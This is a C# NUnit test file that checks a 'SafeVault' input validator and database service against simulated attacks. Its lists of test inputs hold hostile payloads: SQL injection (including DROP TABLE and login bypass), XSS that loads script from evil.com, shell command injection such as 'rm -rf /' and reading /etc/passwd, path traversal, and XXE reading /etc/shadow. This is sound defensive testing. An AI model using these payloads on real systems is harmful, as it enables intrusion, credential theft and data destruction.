using NUnit.Framework;
using SafeVault.Services;
using SafeVault.Database;
using SafeVault.Models;
using Microsoft.Extensions.Configuration;
using System.Collections.Generic;
using System.Threading.Tasks;

namespace SafeVault.Tests
{
    [TestFixture]
    public class SecurityAttackSimulationTests
    {
        private IInputValidationService? _validationService;
        private ISecureDatabaseService? _databaseService;
        private IConfiguration? _configuration;

        [SetUp]
        public void Setup()
        {
            // Create in-memory configuration for testing
            var configBuilder = new ConfigurationBuilder()
                .AddInMemoryCollection(new Dictionary<string, string?>
                {
                    {"ConnectionStrings:DefaultConnection", "Server=(localdb)\\MSSQLLocalDB;Database=SafeVaultTestDB;Trusted_Connection=true;MultipleActiveResultSets=true"}
                });
            
            _configuration = configBuilder.Build();
            _validationService = new InputValidationService();
            _databaseService = new SecureDatabaseService(_configuration, _validationService);
        }

        #region SQL Injection Attack Simulation Tests

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_ClassicUnionAttack_ShouldBeBlocked()
        {
            // Arrange - Classic UNION-based SQL injection
            var maliciousInputs = new[]
            {
                "admin' UNION SELECT * FROM Users --",
                "user' UNION SELECT username, password FROM Users --",
                "' UNION SELECT 1,2,3,4,5 --",
                "test' UNION ALL SELECT null,null,null --",
                "admin' UNION SELECT @@version --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_BooleanBasedBlindAttack_ShouldBeBlocked()
        {
            // Arrange - Boolean-based blind SQL injection
            var maliciousInputs = new[]
            {
                "admin' AND 1=1 --",
                "user' OR '1'='1' --",
                "test' AND 'a'='a' --",
                "admin' OR 1=1 --",
                "user' AND (SELECT COUNT(*) FROM Users) > 0 --",
                "admin' AND (SELECT 'x' FROM Users WHERE username='admin')='x' --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Boolean blind SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_TimeBasedBlindAttack_ShouldBeBlocked()
        {
            // Arrange - Time-based blind SQL injection
            var maliciousInputs = new[]
            {
                "admin'; WAITFOR DELAY '00:00:05' --",
                "user'; IF(1=1) WAITFOR DELAY '00:00:10' --",
                "test' AND (SELECT COUNT(*) FROM Users) > 0; WAITFOR DELAY '00:00:03' --",
                "admin'; BENCHMARK(5000000,MD5(1)) --",
                "user'; pg_sleep(5) --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Time-based blind SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_ErrorBasedAttack_ShouldBeBlocked()
        {
            // Arrange - Error-based SQL injection
            var maliciousInputs = new[]
            {
                "admin' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(@@version,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) --",
                "user' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT @@version), 0x7e)) --",
                "test' AND (SELECT * FROM Users WHERE username='' UNION SELECT NULL,NULL) --",
                "admin' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version),0x7e),1) --",
                "user' OR 1 GROUP BY CONCAT_WS(',',@@version) HAVING MIN(0) --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Error-based SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public void TestSQLInjection_StackedQueriesAttack_ShouldBeBlocked()
        {
            // Arrange - Stacked queries SQL injection
            var maliciousInputs = new[]
            {
                "admin'; DROP TABLE Users; --",
                "user'; INSERT INTO Users VALUES ('hacker', 'password'); --",
                "test'; UPDATE Users SET password='hacked' WHERE username='admin'; --",
                "admin'; DELETE FROM Users WHERE username='victim'; --",
                "user'; CREATE TABLE malicious (id INT); --",
                "test'; ALTER TABLE Users ADD COLUMN hacked VARCHAR(50); --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Stacked queries SQL injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("SQLInjection")]
        public async Task TestSQLInjection_AuthenticationBypass_ShouldBeBlocked()
        {
            // Arrange - Authentication bypass attempts
            var maliciousCredentials = new[]
            {
                ("admin' --", "password"),
                ("admin'/*", "*/--"),
                ("admin' OR '1'='1", "anything"),
                ("admin' OR 1=1 --", "password"),
                ("' OR ''='", "' OR ''='"),
                ("admin'; --", "password"),
                ("' UNION SELECT 'admin', 'password' --", "password")
            };

            // Act & Assert
            foreach (var (username, password) in maliciousCredentials)
            {
                var result = await _databaseService!.AuthenticateUserAsync(username, password, "127.0.0.1", "TestBrowser");
                
                Assert.That(result.Success, Is.False, $"Authentication bypass should be blocked: {username}");
                Assert.That(result.AuthToken, Is.Empty, $"No auth token should be generated for malicious input: {username}");
            }
        }

        #endregion

        #region XSS Attack Simulation Tests

        [Test]
        [Category("XSS")]
        public void TestXSS_ScriptTagInjection_ShouldBeBlocked()
        {
            // Arrange - Basic script tag injection
            var maliciousInputs = new[]
            {
                "<script>alert('XSS')</script>",
                "<script type=\"text/javascript\">alert('XSS')</script>",
                "<script src=\"http://evil.com/xss.js\"></script>",
                "<script>document.cookie='stolen'</script>",
                "<script>window.location='http://evil.com'</script>",
                "<SCRIPT>alert('XSS')</SCRIPT>",
                "<ScRiPt>alert('XSS')</ScRiPt>"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                var sanitized = _validationService.SanitizeInput(input);
                
                Assert.That(isValid, Is.False, $"Script tag XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
                Assert.That(sanitized, Does.Not.Contain("<script>"), $"Script tags should be encoded: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_EventHandlerInjection_ShouldBeBlocked()
        {
            // Arrange - Event handler-based XSS
            var maliciousInputs = new[]
            {
                "<img src=x onerror=alert('XSS')>",
                "<body onload=alert('XSS')>",
                "<div onclick=alert('XSS')>Click me</div>",
                "<input onfocus=alert('XSS') autofocus>",
                "<select onchange=alert('XSS')>",
                "<iframe src=javascript:alert('XSS')></iframe>",
                "<svg onload=alert('XSS')>",
                "<video poster=javascript:alert('XSS')>"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                var sanitized = _validationService.SanitizeInput(input);
                
                Assert.That(isValid, Is.False, $"Event handler XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
                Assert.That(sanitized, Does.Not.Contain("onerror="), $"Event handlers should be encoded: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_JavaScriptProtocolInjection_ShouldBeBlocked()
        {
            // Arrange - JavaScript protocol injection
            var maliciousInputs = new[]
            {
                "javascript:alert('XSS')",
                "JAVASCRIPT:alert('XSS')",
                "JaVaScRiPt:alert('XSS')",
                "javascript:document.cookie='stolen'",
                "javascript:window.location='http://evil.com'",
                "vbscript:MsgBox('XSS')",
                "data:text/html,<script>alert('XSS')</script>",
                "javascript:eval('alert(\"XSS\")')"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"JavaScript protocol XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_HTMLEntityEncodedAttacks_ShouldBeBlocked()
        {
            // Arrange - HTML entity encoded XSS attempts
            var maliciousInputs = new[]
            {
                "&lt;script&gt;alert('XSS')&lt;/script&gt;",
                "&#60;script&#62;alert('XSS')&#60;/script&#62;",
                "&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;",
                "&amp;lt;script&amp;gt;alert('XSS')",
                "\\u003cscript\\u003ealert('XSS')",
                "\\x3cscript\\x3ealert('XSS')",
                "%3Cscript%3Ealert('XSS')%3C/script%3E"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Encoded XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public void TestXSS_DOMBasedAttacks_ShouldBeBlocked()
        {
            // Arrange - DOM-based XSS patterns
            var maliciousInputs = new[]
            {
                "document.write('<script>alert(\"XSS\")</script>')",
                "innerHTML='<img src=x onerror=alert(1)>'",
                "eval('alert(\"XSS\")')",
                "setTimeout('alert(\"XSS\")', 1000)",
                "document.location='javascript:alert(\"XSS\")'",
                "window.open('javascript:alert(\"XSS\")')",
                "document.cookie='<script>alert(\"XSS\")</script>'",
                "location.hash='<script>alert(\"XSS\")</script>'"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"DOM-based XSS should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("XSS")]
        public async Task TestXSS_InSearchResults_ShouldBeSanitized()
        {
            // Arrange - XSS in search functionality
            var xssPayloads = new[]
            {
                "<script>alert('XSS in search')</script>",
                "<img src=x onerror=alert('Search XSS')>",
                "javascript:alert('Search XSS')",
                "<svg onload=alert('Search XSS')>",
                "<iframe src='javascript:alert(\"Search XSS\")'></iframe>"
            };

            // Act & Assert
            foreach (var payload in xssPayloads)
            {
                var result = await _databaseService!.SearchUsersAsync(payload, "all", 1);
                
                Assert.That(result.Success, Is.False, $"XSS in search should be blocked: {payload}");
                Assert.That(result.ErrorMessage, Does.Contain("Invalid"), $"Should indicate invalid search term: {payload}");
            }
        }

        #endregion

        #region Advanced Security Attack Tests

        [Test]
        [Category("Advanced")]
        public void TestLDAPInjection_ShouldBeBlocked()
        {
            // Arrange - LDAP injection attempts
            var maliciousInputs = new[]
            {
                "admin)(|(password=*))",
                "admin*)(uid=*)(|(uid=*",
                "admin)(&(password=*)(uid=admin))",
                "*)(uid=*))(|(uid=*",
                "admin)(cn=*))(&(password=*"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"LDAP injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("Advanced")]
        public void TestCommandInjection_ShouldBeBlocked()
        {
            // Arrange - Command injection attempts
            var maliciousInputs = new[]
            {
                "user; cat /etc/passwd",
                "admin && dir",
                "test | whoami",
                "user`id`",
                "admin$(whoami)",
                "test;rm -rf /",
                "user & net user",
                "admin || echo vulnerable"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Command injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("Advanced")]  
        public void TestPathTraversalAttack_ShouldBeBlocked()
        {
            // Arrange - Path traversal attempts
            var maliciousInputs = new[]
            {
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "....//....//....//etc/passwd",
                "..%252f..%252f..%252fetc%252fpasswd",
                "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Path traversal should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("Advanced")]
        public void TestXMLInjection_ShouldBeBlocked()
        {
            // Arrange - XML/XXE injection attempts
            var maliciousInputs = new[]
            {
                "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>",
                "<!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM \"file:///etc/passwd\" >]><foo>&xxe;</foo>",
                "<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE replace [<!ENTITY ent SYSTEM \"file:///etc/shadow\">]><userInfo><firstName>John</firstName><lastName>&ent;</lastName></userInfo>",
                "<xml><!DOCTYPE root [<!ENTITY % remote SYSTEM \"http://evil.com/evil.dtd\">%remote;]></xml>"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"XML injection should be detected: {input}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        #endregion

        #region Security Bypass Attempt Tests

        [Test]
        [Category("BypassAttempts")]
        public void TestEncodingBypassAttempts_ShouldBeBlocked()
        {
            // Arrange - Various encoding bypass attempts
            var bypassAttempts = new[]
            {
                // URL encoding
                "%3Cscript%3Ealert(1)%3C/script%3E",
                // Double URL encoding  
                "%253Cscript%253Ealert(1)%253C/script%253E",
                // Unicode encoding
                "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
                // Hex encoding
                "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e",
                // Base64 with javascript
                "javascript:eval(atob('YWxlcnQoMSk='))",
                // Mixed case with encoding
                "%3CScRiPt%3EaLeRt(1)%3C/ScRiPt%3E"
            };

            // Act & Assert
            foreach (var attempt in bypassAttempts)
            {
                var isValid = _validationService!.IsValidInput(attempt);
                var containsMalicious = _validationService.ContainsMaliciousContent(attempt);
                
                Assert.That(isValid, Is.False, $"Encoding bypass should be detected: {attempt}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {attempt}");
            }
        }

        [Test]
        [Category("BypassAttempts")]
        public void TestNullByteAndControlCharacters_ShouldBeBlocked()
        {
            // Arrange - Null byte and control character injection
            var maliciousInputs = new[]
            {
                "admin\0' OR '1'='1",
                "user\u0000'; DROP TABLE Users; --",
                "test\x00<script>alert(1)</script>",
                "admin\r\n'; UNION SELECT * FROM Users --",
                "user\t<img src=x onerror=alert(1)>",
                "test\v'; INSERT INTO Users VALUES ('hacker'); --"
            };

            // Act & Assert
            foreach (var input in maliciousInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.False, $"Null byte/control character injection should be detected: {input.Replace('\0', '\\').Replace('\r', 'R').Replace('\n', 'N')}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {input}");
            }
        }

        [Test]
        [Category("BypassAttempts")]
        public void TestCommentBypassAttempts_ShouldBeBlocked()
        {
            // Arrange - Comment-based bypass attempts
            var bypassAttempts = new[]
            {
                "admin' /*comment*/ OR '1'='1' --",
                "user'--comment\nUNION SELECT * FROM Users --",
                "test'#comment\nDROP TABLE Users; --",
                "admin'/* */AND/* */1=1/* */--",
                "user'/*! UNION */ SELECT * FROM Users --",
                "<script>alert(1);</script><!-- comment -->"
            };

            // Act & Assert
            foreach (var attempt in bypassAttempts)
            {
                var isValid = _validationService!.IsValidInput(attempt);
                var containsMalicious = _validationService.ContainsMaliciousContent(attempt);
                
                Assert.That(isValid, Is.False, $"Comment bypass should be detected: {attempt}");
                Assert.That(containsMalicious, Is.True, $"Malicious content should be flagged: {attempt}");
            }
        }

        #endregion

        #region Positive Security Tests

        [Test]
        [Category("PositiveTests")]
        public void TestValidInputs_ShouldPassValidation()
        {
            // Arrange - Valid inputs that should pass
            var validInputs = new[]
            {
                "john_doe123",
                "user@example.com",
                "Valid User Name",
                "SearchTerm2024",
                "product-name-v2",
                "Company Name Inc.",
                "Safe text with spaces and numbers 123",
                "test.email@domain.co.uk"
            };

            // Act & Assert
            foreach (var input in validInputs)
            {
                var isValid = _validationService!.IsValidInput(input);
                var containsMalicious = _validationService.ContainsMaliciousContent(input);
                
                Assert.That(isValid, Is.True, $"Valid input should pass validation: {input}");
                Assert.That(containsMalicious, Is.False, $"Valid input should not be flagged as malicious: {input}");
            }
        }

        [Test]
        [Category("PositiveTests")]
        public void TestValidAuthentication_ShouldSucceed()
        {
            // Arrange
            var validCredentials = new[]
            {
                ("validuser", "ValidPassword123!"),
                ("testuser", "SecurePass456!"),
                ("user123", "MyPassword789!")
            };

            // Act & Assert - Test that valid credentials would be processed
            // (Note: These won't actually authenticate since users don't exist,
            // but they should pass input validation)
            foreach (var (username, password) in validCredentials)
            {
                var usernameValid = _validationService!.IsValidUsername(username);
                var passwordValid = !_validationService.ContainsMaliciousContent(password);
                
                Assert.That(usernameValid, Is.True, $"Valid username should pass: {username}");
                Assert.That(passwordValid, Is.True, $"Valid password should pass: {password}");
            }
        }

        #endregion

        #region Performance and Edge Case Tests

        [Test]
        [Category("Performance")]
        public void TestLargePayloadAttack_ShouldBeHandledEfficiently()
        {
            // Arrange - Large payload that could cause DoS
            var largePayload = new string('A', 10000) + "<script>alert('XSS')</script>";
            
            // Act
            var stopwatch = System.Diagnostics.Stopwatch.StartNew();
            var isValid = _validationService!.IsValidInput(largePayload);
            var containsMalicious = _validationService.ContainsMaliciousContent(largePayload);
            stopwatch.Stop();
            
            // Assert
            Assert.That(isValid, Is.False, "Large malicious payload should be detected");
            Assert.That(containsMalicious, Is.True, "Malicious content should be flagged");
            Assert.That(stopwatch.ElapsedMilliseconds, Is.LessThan(1000), "Validation should complete within 1 second");
        }

        [Test]
        [Category("EdgeCases")]
        public void TestEmptyAndNullInputs_ShouldBeHandledGracefully()
        {
            // Arrange
            string[] edgeCaseInputs = { "", " ", "   ", null! };
            
            // Act & Assert
            foreach (var input in edgeCaseInputs)
            {
                Assert.DoesNotThrow(() => {
                    var isValid = _validationService!.IsValidInput(input);
                    var containsMalicious = _validationService.ContainsMaliciousContent(input);
                }, $"Should handle edge case gracefully: '{input}'");
            }
        }

        #endregion
    }
}